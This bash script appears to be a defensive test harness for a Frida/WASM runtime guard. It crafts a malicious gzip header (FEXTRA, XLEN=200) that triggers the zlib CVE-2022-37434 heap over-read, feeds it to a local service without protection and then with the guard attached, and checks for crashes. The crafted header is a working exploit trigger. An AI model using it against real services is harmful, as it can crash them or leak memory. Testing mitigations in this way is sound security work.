#!/usr/bin/env bash
# C++ / zlib CVE-2022-37434: gzip EXTRA-field heap over-read via inflateGetHeader.
set -uo pipefail
trap "" PIPE
GUARD=/opt/guard
FIFO=/tmp/cpp_in
export GUARD_WASM=$GUARD/guard.wasm
export ASAN_OPTIONS=abort_on_error=1:halt_on_error=1:detect_leaks=0
[ -p "$FIFO" ] || mkfifo "$FIFO"

GOOD=$(python3 - <<'PY'
import gzip,io,binascii
b=io.BytesIO()
with gzip.GzipFile(fileobj=b,mode='wb') as f: f.write(b"hello world")
print(binascii.hexlify(b.getvalue()).decode())
PY
)
# Malicious: FLG=0x04 (FEXTRA), XLEN=200 with a 200-byte EXTRA field. Streamed a
# byte at a time, the EXTRA copy offset passes extra_max(64) -> CVE-2022-37434.
BAD=$(python3 - <<'PY'
import binascii
hdr=bytes([0x1f,0x8b,0x08,0x04, 0,0,0,0, 0,3, 200,0]) + b'\x41'*200
print(binascii.hexlify(hdr).decode())
PY
)

banner(){ echo; echo "============ $* ============"; }

banner "PHASE 1: NO GUARD (vulnerable path reachable)"
: > /tmp/cpp1.log
/opt/cpp_service 2>/tmp/cpp1.log & SVC=$!
sleep 0.5
exec 3>"$FIFO"
echo "$GOOD" >&3; sleep 0.4
echo "$BAD"  >&3; sleep 1.0
exec 3>&-
sleep 0.5
if kill -0 $SVC 2>/dev/null; then echo ">> service ALIVE (no crash observed this run)"; else echo ">> service CRASHED -> CVE-2022-37434 path triggered"; fi
echo "--- service log ---"; cat /tmp/cpp1.log
kill $SVC 2>/dev/null; wait $SVC 2>/dev/null

banner "PHASE 2: GUARD ATTACHED LIVE (no restart, no rebuild)"
: > /tmp/cpp2.log; : > /tmp/cpp2_attach.log
/opt/cpp_service 2>/tmp/cpp2.log & SVC=$!
sleep 0.5
echo ">> service pid=$SVC running UNMODIFIED; attaching Frida+WASM guard..."
python3 /work/instrument/attach.py --pid $SVC --libguard "$GUARD/libguard.so" \
    --agent /work/instrument/agent.js --symbol process_payload --fn-id 1 \
    --ret int --deny -1 >/tmp/cpp2_attach.log 2>&1 & ATT=$!
sleep 2.5
exec 3>"$FIFO"
echo ">> feeding MALICIOUS gzip (FEXTRA, XLEN=200)"; echo "$BAD"  >&3; sleep 0.6
echo ">> feeding LEGITIMATE gzip"                      ; echo "$GOOD" >&3; sleep 0.6
exec 3>&-
sleep 0.6
echo "--- guard decisions ---"; grep -E 'DENY|ALLOW|INSTALLED' /tmp/cpp2_attach.log
echo "--- service log ---"; cat /tmp/cpp2.log
if kill -0 $SVC 2>/dev/null; then echo ">> RESULT: service ALIVE after malicious input -> guard blocked the trigger"; else echo ">> RESULT: service died (unexpected)"; fi
kill $SVC $ATT 2>/dev/null; wait 2>/dev/null
